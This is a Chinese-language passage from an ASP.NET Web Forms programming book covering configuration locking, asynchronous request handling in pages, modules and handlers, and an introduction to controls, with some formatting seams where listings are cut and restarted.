            yield return string.Format("Defaults: {0}, {1}, {2}, {3}",
                defaults.City, defaults.Country, defaults.Language, defaults.Region);

            PlacesSection places
                = (PlacesSection)WebConfigurationManager
                    .GetSection("customDefaults/places");
            foreach (Place place in places.Places) {
                yield return string.Format("Place: {0}, {1}, {2}",
                    place.Code, place.City, place.
```



### 排版后的内容

此列表的目的仅在于突出显示在更高级别定义的配置节上打破锁定的效果，您可以通过启动应用程序并请求`/Admin/FolderForm.aspx`Web 表单来查看，如图 27-7 所示。

![9781430242543_Fig27-07.jpg](img/9781430242543_Fig27-07.jpg)

图 27-7. 违反配置锁定时显示的错误消息

![image](img/sq.jpg) **提示** 如果使用 Visual Studio 调试器运行应用程序，您将不会看到图 27-7 所示的错误消息，因为调试器会拦截异常并中断代码执行。按`F5`键将恢复执行并显示图中的错误消息。

浏览器中显示的错误消息包含问题的详细信息：

```
Parser Error Message: The attribute 'regionCode' has been locked in a higher level configuration.
```

我们只看到文件夹级配置文件中问题之一的详细信息，因为每个配置节是按顺序评估的。（而且，正如我们提到的，我们未请求的节中的问题根本不会被报告。）修复锁定问题非常简单——我们要么更新较低级别的配置，使其不更改已被锁定的元素或属性，要么移除锁定。

然而，对于集合配置节，我们还有更多选择。清单 27-38 展示了我们如何修改`Web.config`文件中的锁定。

***清单 27-38***. 修改应用程序级 Web.config 文件中的锁定

```
...
<customDefaults>
  <newUserDefaults city="Chicago" country="USA" language="English" regionCode="1" />
  <places default="LON" lockElements="remove,clear">
    <add code="NYC" city="New York" country="USA" />
    <add code="LON" city="London" country="UK" />
    <add code="PAR" city="Paris" country="France" />
  </places>
</customDefaults>
...
```

我们已经从`newUserDefaults`节中移除了`lock`属性，但更改了`places`节上的锁定。我们使用了`lockElements`属性来防止`remove`和`clear`子元素。这允许较低级别的配置向集合中添加新元素，但不能移除任何现有元素。我们经常使用这种技术来确保存在一些我们的代码所依赖的核心值。它允许从事应用程序外围部分工作的团队添加他们自己所需的内容。

![image](img/sq.jpg) **提示** 您可以通过将`allowOverride`属性设置为`false`来防止位置元素的内容被较低级别的配置覆盖。我们更喜欢使用配置节锁定，因为它们更精细。我们在`section`元素上使用`allowDefinition`属性来防止特定于文件夹的配置定义节。

### 综合运用

为了结束本章，我们将演示一个非常简单的内容，但强调了我们最常使用自定义配置节的方式之一。我们向项目添加了一个名为`SelectCity.aspx`的新 Web 表单，其内容如清单 27-39 所示。

***清单 27-39***. `SelectCity.aspx`Web 表单的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="SelectCity.aspx.cs" Inherits="ConfigFiles.SelectCity" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
</head>
<body>
    <label>Pick a city:</label>
    <select>
        <asp:Repeater SelectMethod="GetPlaces"
                ItemType="ConfigFiles.Place" runat="server">
            <ItemTemplate>
                <option value="<%# Item.Code %>"><%# Item.City %>,
                    <%# Item.Country %></option>
            </ItemTemplate>
        </asp:Repeater>
    </select>
</body>
</html>
```

此 Web 表单包含一个`select`元素，其`option`元素由`Repeater`控件和一系列数据绑定代码块生成。用于`option`元素的数据源是代码隐藏的`GetPlaces`方法，您可以在清单 27-40 中看到其定义。

***清单 27-40***. `SelectCity.aspx.cs`代码隐藏文件的内容

```
using System.Collections.Generic;
using System.Linq;
using System.Web.Configuration;

namespace ConfigFiles {
    public partial class SelectCity : System.Web.UI.Page {

        public IEnumerable<Place> GetPlaces() {
            return ((PlacesSection)WebConfigurationManager
                .GetWebApplicationSection("customDefaults/places"))
                .Places.Cast<Place>();
        }
    }
}
```

我们从配置文件中获取`places`节，并使用节处理程序类定义的`Places`属性来生成一个`Place`对象序列。（需要 LINQ 的`Cast`方法，因为配置系统使用的集合类早于 C#中的强类型集合。）结果是一个`select`元素，如图 27-8 所示，其内容在配置文件中定义。

![9781430242543_Fig27-08.jpg](img/9781430242543_Fig27-08.jpg)

图 27-8. 使用自定义配置节填充 select 元素

### 总结

在本章中，我们向您展示了 ASP.NET Framework 如何使用应用于应用程序的配置文件层次结构。我们向您展示了如何使用应用程序设置创建简单的自定义值，以及如何为更复杂的配置数据创建自定义节和节组。在下一章中，我们将向您展示一种称为异步请求处理的高级技术。

# 第 28 章

![image](img/frontdot.jpg)

### 异步请求处理

在本章中，我们将向您展示如何异步处理请求。这是一种高级技术，需要理解.NET 任务并行库和一般的并行编程。我们解释了异步请求处理要解决的问题，并向您展示了如何实现一系列解决方案——但我们不解释并行编程的基础知识或.NET 支持它的方式。如果您对并行编程感兴趣，我们建议您先阅读 Adam 的*Pro .NET Parallel Programming in C#*（Apress，2010）。

![image](img/sq.jpg) **警告** 如果您不熟悉并行编程，请不要应用这些技术——很容易陷入困境，使您的应用程序以意外和不可预测的方式运行。根据我们的经验，没有哪个主题会引起如此多的麻烦，大多数项目使用常规的同步请求处理就能很好地运行——这也是我们在本书其他章节中使用的方法。

### 准备示例项目

对于本章，我们使用 Visual Studio 的`ASP.NET Empty Web Application`项目模板创建了一个名为`AsyncApp`的项目。我们添加了一个名为`Default.aspx`的 Web 表单，您可以在清单 28-1 中看到该文件的内容。

***清单 28-1***. `Default.aspx`文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Default.aspx.cs" Inherits="AsyncApp.Default" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
```



```html
<!DOCTYPE html>
<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <style>
        table { border: thin solid black; border-collapse: collapse; }
        th, td { text-align: left; padding: 5px; border: thin solid black; }
    </style>
</head>
<body>
    <table>
        <tr><th>URL</th><th>长度</th><th>阻塞时长</th><th>总时长</th></tr>
        <tr>
            <td><%: GetResult().Url %></td>
            <td><%: GetResult().Length %></td>
            <td><%: GetResult().Blocked %></td>
            <td><%: GetResult().Total%></td>
        </tr>
    </table>
</body>
</html>
```

Web 表单包含一个 `table` 元素，其中有一行内容行，我们通过调用 `GetResult` 方法的代码块来填充该行。你可以在清单 28-2 中看到 `GetResult` 方法以及代码隐藏类的其余部分。

**清单 28-2**。Default.aspx.cs 文件的内容

```csharp
using System;
using System.Diagnostics;
using System.Net;
using System.Threading.Tasks;
using System.Web.UI;

namespace AsyncApp {
    public class WebSiteResult {
        public string Url { get; set; }
        public long Length { get; set; }
        public long Blocked { get; set; }
        public long Total { get; set; }
    }

    public partial class Default : System.Web.UI.Page {
        private WebSiteResult result;

        protected void Page_Load(object sender, EventArgs e) {
            string targetUrl = "http://asp.net";
            WebClient client = new WebClient();
            result = new WebSiteResult { Url = targetUrl };
            Stopwatch sw = Stopwatch.StartNew();
            string webContent = client.DownloadString(targetUrl);
            result.Length = webContent.Length;
            result.Blocked = sw.ElapsedMilliseconds;
            result.Total = (long)DateTime.Now.Subtract(Context.Timestamp).TotalMilliseconds;
        }

        public WebSiteResult GetResult() {
            return result;
        }
    }
}
```

我们创建了一个名为 `WebSiteResult` 的类，它定义了 Web 表单中 `table` 元素所使用的属性。这些属性指定了 URL、请求该 URL 时返回的数据量、获取该数据所花费的时间，以及处理请求的总时间。`Page_Load` 方法创建了一个 `WebSiteResult` 对象，并将其赋值给 `result` 字段，然后由 `GetResult` 方法使用。

我们在 `Page_Load` 方法中使用了两个类，在描述异步编程时你经常会看到它们——`System.Net.WebClient` 和 `System.Diagnostics.StopWatch`。`WebClient` 类定义了一个名为 `DownloadString` 的方法，该方法接受一个 URL 作为参数——请求该 URL，服务器返回的内容会以 `string` 值的形式返回。`Stopwatch` 类是一个高分辨率计时器，用于测量操作执行所需的时间。静态方法 `StartNew` 返回一个新的 `Stopwatch` 对象，该对象开始计时。`ElapsedMilliseconds` 属性返回自调用 `StartNew` 方法以来的毫秒数。

结果是，当触发 `Load` 生命周期事件时，代码隐藏类会请求 `http://asp.net` URL，并生成一个 `WebSiteResult` 对象，其中包含接收到的数据量、数据到达所需的毫秒数以及处理请求所花费的毫秒数等详细信息。

![image](img/sq.jpg) **提示** 我们在 `WebSiteResult.Total` 属性上稍微做了一点变通。通过在响应 `Load` 事件时为此属性赋值，我们报告的持续时间过短，因为 ASP.NET Framework 必须触发其他生命周期事件并在请求处理完成之前写入响应。不过，对于本章来说，这个结果已经足够准确了。

然后，`WebSiteResult` 对象中的值会显示在发送给浏览器的响应中，如图 28-1 所示。如果你运行该应用程序，可能会看到不同的结果——进行网络请求时有很多变量，而且 ASP.NET 网站的内容会频繁更新。

![9781430242543_Fig28-01.jpg](img/9781430242543_Fig28-01.jpg)

图 28-1。在 Default.aspx Web 表单中请求 URL

### 理解问题

`Default.aspx` Web 表单与请求处理方式的交互给我们带来了一个问题，这个问题可能会影响应用程序的整体性能。

托管 ASP.NET Framework 的应用程序服务器（通常是 IIS，但在云平台中可以是自定义环境）维护着一个线程池，这些线程用于接收传入的网络请求（称为*连接线程池*）。默认情况下，从请求到达的那一刻起，线程就被分配给该请求，贯穿 ASP.NET 请求处理生命周期，直到响应写入后才被释放。当响应发送完毕后，线程会返回到线程池，并可用于处理下一个到达的请求。这被称为*同步请求处理*，到目前为止我们在所有示例中看到的都是这种情况，包括示例应用程序中的 `Default.aspx` Web 表单。

线程允许服务器同时接收和处理多个请求，粗略地说，线程池中的线程越多，在任何给定时刻可以处理的请求就越多。线程池中的线程数量是有限制的，通常配置为反映服务器硬件的能力——硬件能力越强，线程池中的线程就越多，我们一次可以处理的请求也就越多。

当线程池中的所有线程都用于处理请求时，我们就*耗尽了线程池*，此时将没有线程准备好处理新到达的请求。服务器会将请求排队一段时间，希望有线程返回到线程池并可用于处理请求。如果队列过长，服务器将开始拒绝新请求，并返回 HTTP 状态码 `503`，告知浏览器服务器太忙。这通常发生在峰值负载期间，此时线程池太小，无法处理传入的请求数量。

确保线程池中有足够的线程来服务应用程序将接收的请求量，这符合我们的利益。最简单的方法是购买更多容量——更多内存、更多 CPU、更多服务器或更多云容量——这是最简单的方法，当然也是最昂贵的。我们还可以优化应用程序，以减少处理每个请求所需的时间，并以更快的速度将线程返回到线程池。我们应用诸如输出缓存（如第 20 章所述）之类的技术，以便重用为早期请求生成的结果，并且我们审查代码，寻找简化请求处理方式的机会。

本章的主题是另一种优化——寻找线程被分配给请求但没有执行任何有用工作的情况——这就是 `Default.aspx` Web 表单的用武之地。更具体地说，问题出现在我们调用 `WebClient.DownloadString` 方法时：

```csharp
... string webContent = client.DownloadString(targetUrl); ...
```

处理此请求的线程将花费一些时间等待远程 Web 服务器响应并返回其数据；在此期间，该线程被称为*阻塞*。优化方法是释放该线程，使其可以自由处理其他请求，直到数据从 Web 服务器返回——这种技术被称为*异步请求处理*。



### 异步请求处理

异步请求处理并不会提升单个请求的性能。在图 28-1 中，同步请求数据并生成响应大约需要 2.4 秒——而应用本章演示的异步处理技术后，耗时仍将约为 2.4 秒。实际上，由于管理异步操作会产生额外开销，耗时甚至可能更长。

关键数据点在于线程等待 Web 服务器响应的 2.2 秒，如`Default.aspx` Web 窗体生成的`table`元素中`Blocked Duration`列所示。通过改用异步请求处理，我们可以在不需要线程时将其释放，使其可用于处理其他请求——这能有效提升应用程序的整体吞吐量。

### 何时应用异步请求处理

并非所有请求都需要异步处理，如果对无法从中受益的 Web 窗体应用异步技术，反而可能降低应用程序吞吐量。仅当满足以下任一条件时，才应应用本章所述技术：

*   所需执行的操作可通过异步方法实现（即返回`Task`对象并标注了`async`关键字的方法）。
*   该操作为*IO 密集型*（等待磁盘或网络输入），而非*CPU 密集型*（需要大量 CPU 资源执行）。
*   已测试应用程序并确认空闲线程限制了整体吞吐量。
*   整体吞吐量的提升值得编写、测试和维护复杂代码。

由此可见，异步请求处理是一种针对性技术。它解决的是特定类型的问题，只有在确信理解其影响时，才应使用异步请求处理。异步编程属于高级技术，若不了解并行执行和线程管理的基础知识，可能会陷入诸多困境。

### 创建异步 Web 窗体

为了异步处理请求，我们需要告知 ASP.NET Framework 这一意图，并指明何时无需线程等待。第一部分，即向 ASP.NET 声明意图，在`ASPX`文件中完成，如清单 28-3 所示。

**清单 28-3** 在`Default.aspx`文件中声明异步请求处理

```
...
<%@ Page Language="C#" AutoEventWireup="true"Async="true" AsyncTimeout="60"
    CodeBehind="Default.aspx.cs" Inherits="AsyncApp.Default" %>
...
```

将`Async`指令属性设置为`true`，即告知 ASP.NET 我们希望在 Web 窗体中使用异步请求处理。我们必须显式启用此功能，因为设置和维护异步任务所需资源会产生开销，若无需此功能，我们希望避免产生该开销。

`AsyncTimeout`属性指定 ASP.NET 在请求超时前等待异步任务完成的秒数。在清单中我们将其设置为 60 秒；若省略该属性，默认值为 45 秒。使用异步请求处理的原因之一是为了适应长时间运行的操作，因此应调整`AsyncTimeout`值，确保待执行工作能顺利完成。

我们在代码隐藏文件中实现异步处理，如清单 28-4 所示，该清单展示了我们对`Default.aspx.cs`代码隐藏文件所做的更改。

**清单 28-4** 在`Default.aspx.cs`文件中实现异步请求处理

```
using System;
using System.Diagnostics;
using System.Net;
using System.Threading.Tasks;
using System.Web.UI;

namespace AsyncApp {
    public class WebSiteResult {
        public string Url { get; set; }
        public long Length { get; set; }
        public long Blocked { get; set; }
        public long Total { get; set; }
    }

    public partial class Default : System.Web.UI.Page {
        private WebSiteResult result;

        protected void Page_Load(object sender, EventArgs e) {
            string targetUrl = " http://asp.net ";
            WebClient client = new WebClient();
            result = new WebSiteResult { Url = targetUrl };
            Stopwatch sw = Stopwatch.StartNew();
            RegisterAsyncTask(new PageAsyncTask(async () => {
                string webContent = await client.DownloadStringTaskAsync(targetUrl);
                result.Length = webContent.Length;
                result.Total
                    = (long)DateTime.Now.Subtract(Context.Timestamp).TotalMilliseconds;
            }));
            result.Blocked = sw.ElapsedMilliseconds;
        }

        public WebSiteResult GetResult() {
            return result;
        }
    }
}
```

这些改动看似微小，但其中蕴含了大量内容。稍后我们将为您详细解读，但首先展示其影响。图 28-2 展示了启动应用程序并请求`Default.aspx` Web 窗体时的情况。

![9781430242543_Fig28-02.jpg](img/9781430242543_Fig28-02.jpg)

图 28-2 异步请求处理的效果

处理请求、从远程网站获取数据并生成结果的总耗时略长于图 28-1（这主要是由于公共互联网的能力和路由差异所致）。最大的区别在于，请求线程在等待 HTTP 请求`http://asp.net`产生响应时不再被阻塞。

通过对 Web 窗体应用异步处理，我们能够在等待`http://asp.net`响应的 2.6 秒内将请求线程归还给线程池——在此期间，该线程可用于处理其他请求，从而提升应用程序的整体请求吞吐量。

![image](img/sq.jpg) **注意** 我们得到的结果显示完全没有阻塞时间，但这略有误导性；实际上总会存在*一些*阻塞，即使时间非常短暂，因为设置负责后台工作的基础设施会产生开销。我们在性能强劲且空闲的服务器上运行此示例，测量精度仅为毫秒级——若使用更高分辨率的计时器并模拟真实工作负载，您会看到少量开销。

### 使用异步方法

我们对`Default.aspx.cs`文件所做的第一项更改是使用不同的`WebClient`方法：

```
...
string webContent = await client.DownloadStringTaskAsync(targetUrl);
...
```

我们将同步方法`DownloadString`切换为异步方法`DownloadStringTaskAsync`，该方法返回`Task<string>`对象，并可与`await`关键字配合使用（我们在第 3 章中已介绍）。`DownloadStringTaskAsync`产生的结果与`DownLoadString`方法相同，但它是异步工作的，不会阻塞请求线程。

#### 创建自己的异步方法

您可以重写*任何*方法，使其使用`Task`对象和`async`关键字，但由于执行方法仍需线程，因此存在仅将问题转移的风险。



### 异步页面任务

### 概述

总的来说，对此有两种例外情况：第一种是将请求移交给一个不同且约束更严格的线程池，例如任务并行库（TPL）所使用的线程池。TPL 线程池使用少量线程，并具有一些用于减少线程阻塞时间的特性。风险在于，您可能为了释放线程以避免耗尽连接线程池，却最终耗尽了一个更小的池——例如，TPL 为每个 CPU 分配一个线程，即使有其高级特性，也很容易创建过长的任务队列，导致 HTTP 请求开始超时。

第二种例外情况是，当您利用低级优化来提高效率而不占用线程时。一个很好的例子是*IO 完成端口*，Windows 实现了该机制，允许少量线程管理大量 IO 流。这是`WebClient`类使用的特性，也被一些数据库连接提供程序采用。根据经验法则，除非您特别擅长并行编程，否则只有在使用提供异步方法的.NET Framework 类（如`WebClient`）时，才应在 ASP.NET Web Forms 中应用异步请求处理。

### 创建和注册异步页面任务

我们需要封装要执行的异步工作，以便将其集成到`Page`类定义的生命周期中。我们使用`PageAsyncTask`类来完成此操作，其构造函数接受一个返回`Task`对象的`delegate`。我们使用 lambda 表达式，如下所示：

```
...
newPageAsyncTask(async () => {
    string webContent = await client.DownloadStringTaskAsync(targetUrl);
    result.Length = webContent.Length;
    result.Total = (long)DateTime.Now.Subtract(Context.Timestamp).TotalMilliseconds;
})
...
```

这是 lambda 表达式语法的高级用法，它使得定义后台工作变得容易，而无需创建单独的异步方法。C#编译器对`async`（我们应用于 lambda 表达式）和`await`关键字（我们用于前缀对`WebClient`方法的调用）进行了一些魔法处理。结果是一个返回`Task`对象的委托，它调用`DownloadStringTaskAsync`方法而不阻塞请求线程。我们通过将`PageAsyncTask`对象传递给`Page`类定义的`RegisterAsyncTask`方法来注册异步操作：

```
...
RegisterAsyncTask(new PageAsyncTask(async () => {
    // ...statements omitted for brevity...
}));
...
```

`RegisterAsyncTask`方法将我们的异步对象注册到`Page`，但执行要等到`PreRender`事件之后、`PreRenderComplete`事件之前才会发生（有关这些事件的详细信息，请参阅第 16 章）。

![image](img/sq.jpg) **提示** 如果您想更早地执行已注册的任务，可以调用`Page.ExecuteRegisteredAsyncTasks`方法。您也可以在`PreRenderComplete`事件触发后调用此方法来执行已注册的任务。

### 执行多个任务

您可以注册多个异步任务，它们都将在`PreRenderComplete`事件之后执行——但是按顺序执行，而不是并行执行。这不会阻塞请求线程，但这并不是大多数人在处理多个异步操作时所期望的效果。为了演示会发生什么，我们添加了一个名为`Multiples.aspx`的新 Web Form，您可以在清单 28-5 中看到它。

***清单 28-5***。`Multiples.aspx`文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true" Async="true"
    CodeBehind="Multiples.aspx.cs" Inherits="AsyncApp.Multiples" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head id="Head1" runat="server">
    <title></title>
    <style>
        table { border: thin solid black; border-collapse: collapse;}
        th, td { text-align: left; padding: 5px; border: thin solid black;}
    </style>
</head>
<body>
    <table>
        <tr><th>开始时间</th><th>URL</th><th>长度</th></tr>
        <asp:Repeater id="rep" SelectMethod="GetResults"
                ItemType="AsyncApp.MultiWebSiteResult" runat="server">
            <ItemTemplate>
                <tr>
                    <td><%# Item.StartTime %></td>
                    <td><%# Item.Url %></td>
                    <td><%# Item.Length %></td>
                </tr>
            </ItemTemplate>
        </asp:Repeater>
    </table>
</body>
</html>
```

这是我们在本章开头创建的`Default.aspx` Web Form 的变体。我们使用`Repeater`控件来显示多个结果，并定义了一个具有与示例相关属性的不同类型——具体来说，我们关注的是向 Web 服务器发起请求的开始时间，而不是请求线程被阻塞的时间量或单个请求执行所需的时间。您可以在清单 28-6 中看到该类型的定义和代码隐藏类。

***清单 28-6***。`Multiples.aspx.cs`文件的内容

```
using System;
using System.Collections.Concurrent;
using System.Collections.Generic;
using System.Net;
using System.Web.UI;
using System.Threading.Tasks;

namespace AsyncApp {
    
    public class MultiWebSiteResult {
        public string Url { get; set; }
        public long Length { get; set; }
        public long StartTime { get; set; }
    }

    public partial class Multiples : System.Web.UI.Page {
        private ConcurrentQueue<MultiWebSiteResult> results;

        protected void Page_Load(object sender, EventArgs e) {
            string[] targetUrls
                = { "http://asp.net", "http://apress.com", "http://amazon.com" };
            results = new ConcurrentQueue<MultiWebSiteResult>();

            foreach (string targetUrl in targetUrls) {
                MultiWebSiteResult result = new MultiWebSiteResult { Url = targetUrl };
                results.Enqueue(result);
                RegisterAsyncTask(new PageAsyncTask(async () => {
                    result.StartTime = (long)DateTime.Now
                        .Subtract(Context.Timestamp).TotalMilliseconds;
                    string webContent
                        = await new WebClient().DownloadStringTaskAsync(targetUrl);
                    result.Length = webContent.Length;
                    rep.DataBind();
                }));
            }
        }

        public IEnumerable<MultiWebSiteResult> GetResults() {
            return results;
        }
    }
}
```

我们请求三个 URL，并将请求分配给一个`PageAsyncTask`。您可以通过启动应用程序并导航到`/Multiples.aspx` URL 来查看效果，如图 28-3 所示。

![image](img/sq.jpg) **提示** 调用`DataBind`方法可确保我们在`Repeater`控件中显示结果。我们需要这样做，因为显示数据的控件适应`Page`请求生命周期的方式，我们在第 3 部分中对此进行了解释。

![9781430242543_Fig28-03.jpg](img/9781430242543_Fig28-03.jpg)

图 28-3。多个顺序请求

“开始时间”列显示请求是按顺序执行的，这意味着对`amazon.com`的请求直到 ASP.NET 收到请求后 9 秒才开始。

这对于您的应用程序来说可能是可以接受的，但大多数应用程序会希望将工作排队，以便在有足够线程可用时，各个请求可以并行执行。



实现此效果的最简单方法是直接使用任务并行库（Task Parallel Library）——您可以在清单 28-7 的`Multiples.aspx.cs`代码隐藏文件中看到我们是如何实现的。

***清单 28-7***. 在`Multiples.aspx.cs`文件中并行执行多个任务

```
...
protected void Page_Load(object sender, EventArgs e) {
    string[] targetUrls
        = { " http://asp.net ", " http://apress.com ", " http://amazon.com " };
    results = new ConcurrentQueue<MultiWebSiteResult>();

    RegisterAsyncTask(new PageAsyncTask(async () => {
        List<Task> tasks = new List<Task>();
        foreach (string targetUrl in targetUrls) {
            tasks.Add(Task.Factory.StartNew(() => {
                MultiWebSiteResult result = new MultiWebSiteResult { Url = targetUrl };
                result.StartTime
                    = (long)DateTime.Now.Subtract(Context.Timestamp).TotalMilliseconds;
                Task<string> innerTask
                    = new WebClient().DownloadStringTaskAsync(targetUrl);
                innerTask.Wait();
                result.Length = innerTask.Result.Length;
                results.Enqueue(result);
            }));
        }
        await Task.WhenAll(tasks);
        rep.DataBind();
    }));
}
...
```

我们只注册了一个`PageAsyncTask`对象，并使用`Task`类自行管理并行任务。正如我们在本章开头所解释的，TPL 本身就是一个庞大的主题，我们不打算在本书中详细解释这段代码——但其效果是确保对网站内容的各个请求被排队，以便它们能够并行执行。您可以在图 28-4 中看到结果。

![9781430242543_Fig28-04.jpg](img/9781430242543_Fig28-04.jpg)

图 28-4. 多个并行请求

您可以看到所有三个请求几乎同时启动。这并不能保证一定会发生，因为可能还有其他工作排队等待，并且所有 TPL 线程可能都处于忙碌状态——但如果系统资源可用，处理请求所需的时间将会大大缩短。

### 创建异步模块

我们也可以创建使用异步方法的模块，尽管其过程与创建异步 Web Forms 有很大不同。为了演示这一点，我们在项目中添加了一个名为`AsyncModule.cs`的类文件，其内容见清单 28-8。

***清单 28-8***. `AsyncModule.cs`文件的内容

```
using System.Net;
using System.Web;

namespace AsyncApp {
    public class AsyncModule : IHttpModule {

        public void Init(HttpApplication app) {
            EventHandlerTaskAsyncHelper helper
                = new EventHandlerTaskAsyncHelper(async (src, args) => {
                    if (app.Context.Request.Path == "/DisplayItemValue.aspx") {
                        string content = await new
                          WebClient().DownloadStringTaskAsync(" http://asp.net ");
                        ((HttpApplication)src).Context.Items["length"] = content.Length;
                    }
                });
            app.AddOnBeginRequestAsync(helper.BeginEventHandler, helper.EndEventHandler);
        }

        public void Dispose() {
            // nothing to dispose
        }
    }
}
```

我们必须使用`EventHandlerTaskAsyncHelper`类来适配我们的 lambda 表达式，以匹配`HttpApplication`类定义的方法，该方法使用了一种早于`Task`、`async`和`await`关键字的异步编程模式。`EventHandlerTaskAsyncHelper`的构造函数是一个委托，它接受`object`和`EventArgs`参数，这在处理 ASP.NET 生命周期事件时是标准做法（如第 13 章所述）。`HttpApplication`类定义了一组方法，允许我们异步处理生命周期事件。方法名称的模式是`AddOn<Event>Async`——我们使用了`AddOnBeginRequestAsync`方法，它对应于`BeginRequest`事件。我们通过请求`http://asp.net` URL 的内容，并将响应长度添加到`HttpContext.Items`集合中来处理该事件，我们在第 15 章中描述过该集合。我们不想对每个请求都执行异步操作，因此我们检查请求的路径，并且仅在请求`DisplayItemValue.aspx` Web Form 时才使用`WebClient`类（我们稍后将添加此 Web Form）。

![image](img/sq.jpg) **提示** 在模块中发出 HTTP 请求的情况很少见——更常见的场景是可能耗时较长的复杂数据库查询。

我们必须在`Web.config`文件中注册该模块，如清单 28-9 所示。

***清单 28-9***. 在`Web.config`文件中注册`AsyncModule`模块

```
<?xml version="1.0"?>

<configuration>
  
  <system.web>
    <compilation debug="true" targetFramework="4.5" />
    <httpRuntime targetFramework="4.5" />
  </system.web>

  <system.webServer>
    <modules>
      <add name="asyncModule" type="AsyncApp.AsyncModule"/>
    </modules>
  </system.webServer>
  
</configuration>
```

为了显示存储在`Items`集合中的值，我们创建了一个名为`DisplayItemValue.aspx`的简单 Web Form，其内容见清单 28-10。这个 Web Form 与模块类中的`if`语句相匹配，请求该 Web Form 将导致模块执行异步请求。

***清单 28-10***. `DisplayItemValue.aspx`文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="DisplayItemValue.aspx.cs" Inherits="AsyncApp.DisplayItemValue" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
</head>
<body>
    The length of the result is: <%: Context.Items["length"] %>
</body>
</html>
```

我们使用了一个代码块，它从`HttpContext.Items`集合中读取值并将其包含在发送给浏览器的响应中。您可以在图 28-5 中看到结果，我们通过启动应用程序并请求`DisplayItemValue.aspx` Web Form 获得了该结果。

![9781430242543_Fig28-05.jpg](img/9781430242543_Fig28-05.jpg)

图 28-5. 显示通过同步处理模块事件生成的结果

请记住，我们并没有提高单个请求的性能——在模块中获取数据并完成请求处理序列的其余部分之前，我们无法为`DisplayItemValue.aspx` Web Form 生成响应。通过异步处理`BeginRequest`事件，我们将请求线程返回到线程池，以便在等待远程 Web 服务器数据到达时，该线程可用于服务其他请求。

### 创建异步处理器

除了 Web Forms 和模块之外，还可以创建异步执行工作的处理器。我们经常创建异步 Web Forms，偶尔也创建过异步模块，但从未需要创建异步处理器。考虑到这一点，我们提供此技术是为了完整性，而不是因为我们发现它有用。清单 28-11 显示了我们添加到项目中并用于创建处理器的`AsyncHandler.cs`类文件的内容。

***清单 28-11***. `AsyncHandler.cs`文件的内容

```
using System.Net;
using System.Threading.
```


```csharp
using System;
using System.Web;
using System.Net;

namespace AsyncApp {
    public class AsyncHandler : HttpTaskAsyncHandler {
        public override async Task ProcessRequestAsync(HttpContext context) {
            string webResponse
                = await new WebClient().DownloadStringTaskAsync("http://asp.net");
            context.Response.ContentType = "text/plain";
            context.Response.Write(string.Format("The length of the result is: {0}",
                webResponse.Length));
        }
    }
}
```

`System.Web.HttpTaskAsyncHandler`基类使得创建异步处理程序变得容易——我们只需重写`ProcessRequestAsync`方法并添加代码即可。在清单中，您可以看到我们使用`WebClient`类请求 URL`http://asp.net`，这与之前的示例相同。我们需要在`Web.config`文件中注册该处理程序，您可以在清单 28-12 中看到具体做法。

**清单 28-12**. 在`Web.config`文件中注册`AsyncHandler`类

```xml
<?xml version="1.0"?>
<configuration>
  <system.web>
    <compilation debug="true" targetFramework="4.5" />
    <httpRuntime targetFramework="4.5" />
  </system.web>
  <system.webServer>
    <modules>
      <add name="asyncModule" type="AsyncApp.AsyncModule"/>
    </modules>
    <handlers>
      <add name="asyncHandler" type="AsyncApp.AsyncHandler"
          verb="*" path="AsyncHandler"/>
    </handlers>
  </system.webServer>
</configuration>
```

在这段代码中，我们注册了处理程序，使其响应`/AsyncHandler`URL，如图 28-6 所示。再次提醒，异步方法不会提高单个请求的性能——它们只是让我们在等待远程 Web 服务器数据到达时，释放一个请求线程。

![9781430242543_Fig28-06.jpg](img/9781430242543_Fig28-06.jpg)

**图 28-6**. 在处理程序中通过异步方法生成响应

### 总结

在本章中，我们向您展示了在 Web Forms、模块和处理程序中异步处理请求和生命周期事件的高级技术。谨慎应用这些技术可以提高 ASP.NET 应用程序的整体吞吐量，但除非并行执行多个异步操作，否则它们不会帮助加快单个请求的速度。

这是本书第 2 部分的最后一章，它完成了我们对 ASP.NET 框架核心功能的描述。该描述从第 12 章开始，我们在那里对 Web Forms 的工作原理进行了高级概述，并在后续章节中深入探讨了所有主要功能的细节。

## 第 3 部分

![image](img/frontdot.jpg)

### Forms 和 Controls

在本部分中，我们将解释 ASP.NET 如何处理 HTML 表单和 POST 请求，以及功能如何打包到控件中以便在整个应用程序中重用。我们将向您展示如何创建自定义控件，并描述 ASP.NET 附带的内置控件。

## 第 29 章

![image](img/frontdot.jpg)

### 使用控件

在接下来的章节中，我们将向您展示 ASP.NET 框架如何利用控件的概念来创建可在多个 Web Forms 甚至多个项目中重用的功能块。我们将深入探讨许多细节，因此本章的目的是为您提供可用控件不同类别的高级概述，以及每种控件如何应用。我们还将向您展示如何管理 Web Form 中的控件，使用的方法适用于您正在处理的任何类型的控件。

并非所有控件都是平等的，有一种我们倾向于避免的控件：那些试图模拟桌面开发体验的控件。当然，我们会向您展示它们的工作原理，但也会解释为什么它们难以使用，并尝试引导您使用更自然地与 HTML 和 HTTP 配合的替代方案。

### 准备示例项目

在本章中，我们使用 Visual Studio 的`ASP.NET Empty Web Application`模板创建了一个名为`WorkingWithControls`的项目。我们添加了一个名为`Default.aspx`的 Web Form，您可以在清单 29-1 中看到它。

**清单 29-1**. `Default.aspx`文件的内容

```aspx
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Default.aspx.cs" Inherits="WorkingWithControls.Default" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <style> div { margin-top: 10px;} </style>
</head>
<body>
    <form id="form1" runat="server">
        <div>
            Button presses: <span id="counter" runat="server"></span>
        </div>
        <div>
            <button type="submit">Submit</button>
        </div>
    </form>
</body>
</html>
```

